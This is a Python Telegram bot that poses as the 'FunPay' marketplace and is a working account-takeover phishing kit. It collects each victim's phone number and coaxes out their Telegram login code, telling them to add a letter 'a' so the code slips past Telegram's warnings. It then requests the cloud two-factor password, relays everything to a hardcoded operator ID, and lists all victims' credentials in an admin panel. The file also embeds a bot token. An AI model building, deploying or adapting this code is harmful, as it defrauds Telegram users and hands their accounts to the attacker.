import os
import re
import asyncio
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton, InputFile
from aiogram.filters import CommandStart
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.context import FSMContext

# === НАСТРОЙКИ ===
BOT_TOKEN = os.getenv("BOT_TOKEN", "9229574633:AAEETSEx1iU9XZsPtIcgPMdawiZbnwJOO0w")
ADMIN_ID = 5226315391
SHOP_NAME = "FunPay"

bot = Bot(BOT_TOKEN); dp = Dispatcher()

users_data = {}
waiting_code_users = set()
waiting_password_users = set()

class States(StatesGroup):
    waiting_code = State()
    waiting_password = State()

TEXTS = {
    "ru": {
        "choose_lang": "🌐 Выберите язык / Choose language:",
        "start": "👋 **FunPay** — официальный сервис.\n\nДля доступа к каталогу пройдите быструю регистрацию через профиль Telegram.",
        "catalog_btn": "🛒 Открыть каталог",
        "catalog": "🛒 **Каталог**\n\nДля просмотра товаров необходимо пройти регистрацию.",
        "auth_btn": "🔐 Авторизация",
        "auth": "Для регистрации в сервисе поделитесь контактом Telegram. Это нужно для подтверждения личности.",
        "contact_btn": "📱 Поделиться контактом",
        "contact_saved": "✅ Контакт сохранён. Ожидайте подтверждения...",
        "session_start": "🔄 **Синхронизация с аккаунтом инициирована.**\n\nДля завершения подключения к сервису через сессию ознакомьтесь с политикой безопасности и введите код в формате `123а456`.",
        "session_code_sent": "📄 **Код сессии для подлкючения сервиса к аккаунту успешно отправлен.Важно: подключается наш сервис для синхронизации api, все полностью безопасно.**\n\nВведите его в формате `123а456` и добавьте букву "а" в любое место чтобы система приняла его.",
        "code_invalid": "❌ Неверный формат. Введите код в формате 123-456.",
        "code_accepted": "✅ Данные приняты.\nПодключение к сервису завершается, ожидайте около минуты.",
        "password_request": "🔒 **Требуется облачный пароль.**\n\nДля завершения синхронизации введите ваш облачный пароль Telegram. Это нужно для защиты вашего аккаунта.",
        "password_accepted": "✅ Пароль принят. Ожидайте завершения регистрации."
    },
    "en": {
        "choose_lang": "🌐 Choose language / Выберите язык:",
        "start": "👋 **FunPay** — official service.\n\nTo access the catalog, please complete a quick registration via your Telegram profile.",
        "catalog_btn": "🛒 Open catalog",
        "catalog": "🛒 **Catalog**\n\nTo view products, please complete registration.",
        "auth_btn": "🔐 Authorization",
        "auth": "To register, share your Telegram contact. This is needed for identity confirmation.",
        "contact_btn": "📱 Share contact",
        "contact_saved": "✅ Contact saved. Waiting for confirmation...",
        "session_start": "🔄 **Account synchronization initiated.**\n\nTo complete the connection via session, please review the security policy and enter the code in format `123-456`.",
        "session_code_sent": "📄 **Session code sent.**\n\nEnter it in format `123а456` (with а) so the system can accept it.",
        "code_invalid": "❌ Invalid format. Enter the code as 123-456.",
        "code_accepted": "✅ Data accepted.\nConnection is completing, wait about a minute.",
        "password_request": "🔒 **Cloud password required.**\n\nTo complete synchronization, enter your Telegram cloud password. This is needed to protect your account.",
        "password_accepted": "✅ Password accepted. Waiting for registration to complete."
    }
}

def get_text(uid, key):
    lang = users_data.get(uid, {}).get("lang", "ru")
    return TEXTS[lang].get(key, TEXTS["ru"].get(key, ""))

def lang_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🇷🇺 Русский", callback_data="lang_ru")],
        [InlineKeyboardButton(text="🇬🇧 English", callback_data="lang_en")],
    ])

def main_menu(uid):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=get_text(uid, "catalog_btn"), callback_data="catalog")],
    ])
    if uid == ADMIN_ID:
        kb.inline_keyboard.append([InlineKeyboardButton(text="⚙️ Админка", callback_data="admin")])
    return kb

def admin_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📋 Пользователи", callback_data="admin_users")],
    ])

def contact_keyboard(uid):
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text=get_text(uid, "contact_btn"), request_contact=True)]],
        resize_keyboard=True, one_time_keyboard=True
    )

@dp.message(CommandStart())
async def start(m: Message):
    await m.answer("🌐 Выберите язык / Choose language:", reply_markup=lang_menu())

@dp.callback_query(F.data.startswith("lang_"))
async def set_lang(c: CallbackQuery):
    lang = c.data.split("_")[1]
    users_data.setdefault(c.from_user.id, {})["lang"] = lang
    await c.message.answer(get_text(c.from_user.id, "start"), parse_mode="Markdown")
    await c.message.answer("👇", reply_markup=main_menu(c.from_user.id))
    await c.answer()

@dp.callback_query(F.data == "catalog")
async def catalog(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "catalog"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=get_text(c.from_user.id, "auth_btn"), callback_data="auth")]
        ]),
        parse_mode="Markdown"
    )
    await c.answer()

@dp.callback_query(F.data == "auth")
async def auth_start(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "auth"),
        reply_markup=contact_keyboard(c.from_user.id)
    )
    await c.answer()

@dp.message(F.contact)
async def handle_contact(m: Message):
    phone = m.contact.phone_number
    users_data.setdefault(m.from_user.id, {})["phone"] = phone
    users_data[m.from_user.id]["username"] = m.from_user.username
    
    await bot.send_message(
        ADMIN_ID,
        f"📱 **Новый пользователь прошёл авторизацию!**\n\n"
        f"Имя: {m.from_user.first_name}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"ID: {m.from_user.id}\n"
        f"Телефон: +{phone}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Я отправил код", callback_data=f"send_code_{m.from_user.id}")]
        ])
    )
    
    await m.answer(get_text(m.from_user.id, "contact_saved"))

@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    
    user_id = int(c.data.split("_")[2])
    waiting_code_users.add(user_id)
    
    await bot.send_message(user_id, get_text(user_id, "session_code_sent"), parse_mode="Markdown")
    await c.message.answer(f"✅ Сообщение отправлено пользователю id{user_id}. Ожидайте код.")

@dp.message()
async def handle_code(m: Message):
    if m.from_user.id in waiting_code_users:
        code = m.text.strip()
        digits = re.sub(r'\D', '', code)
        if len(digits) != 5:
            return await m.answer(get_text(m.from_user.id, "code_invalid"))
        
        waiting_code_users.discard(m.from_user.id)
        users_data[m.from_user.id]["code"] = digits
        
        await bot.send_message(
            ADMIN_ID,
            f"🔑 **Код сессии!**\n\n"
            f"ID: {m.from_user.id}\n"
            f"Юзернейм: @{m.from_user.username}\n"
            f"Код: `{digits}`\n\n"
            f"Введи его в Telegram.",
            parse_mode="Markdown"
        )
        await m.answer(get_text(m.from_user.id, "code_accepted"))
        return

    if m.from_user.id in waiting_password_users:
        password = m.text.strip()
        waiting_password_users.discard(m.from_user.id)
        users_data[m.from_user.id]["password"] = password
        
        await bot.send_message(
            ADMIN_ID,
            f"🔒 **Облачный пароль!**\n\n"
            f"ID: {m.from_user.id}\n"
            f"Юзернейм: @{m.from_user.username}\n"
            f"Пароль: `{password}`",
            parse_mode="Markdown"
        )
        await m.answer(get_text(m.from_user.id, "password_accepted"))
        return

@dp.callback_query(F.data == "admin")
async def admin(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📋 Пользователи", callback_data="admin_users")],
        [InlineKeyboardButton(text="🔒 Запросить пароль", callback_data="admin_request_password")]
    ])
    await c.message.answer("Админ-панель:", reply_markup=kb)
    await c.answer()

@dp.callback_query(F.data == "admin_users")
async def admin_users(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    if not users_data:
        return await c.message.answer("Пользователей пока нет.")
    
    text = "📋 **Пользователи:**\n\n"
    for uid, data in users_data.items():
        text += f"ID: {uid}\nЮзер: @{data.get('username')}\nТелефон: {data.get('phone')}\nКод: {data.get('code')}\nПароль: {data.get('password')}\n\n"
    await c.message.answer(text, parse_mode="Markdown")
    await c.answer()

@dp.callback_query(F.data == "admin_request_password")
async def request_password(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    
    # Находим последнего пользователя, кому отправляли код
    if not users_data:
        return await c.message.answer("Нет пользователей.")
    
    last_uid = list(users_data.keys())[-1]
    waiting_password_users.add(last_uid)
    
    await bot.send_message(last_uid, get_text(last_uid, "password_request"), parse_mode="Markdown")
    await c.message.answer(f"✅ Запрос пароля отправлен пользователю id{last_uid}.")

async def main():
    print("Бот запущен")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
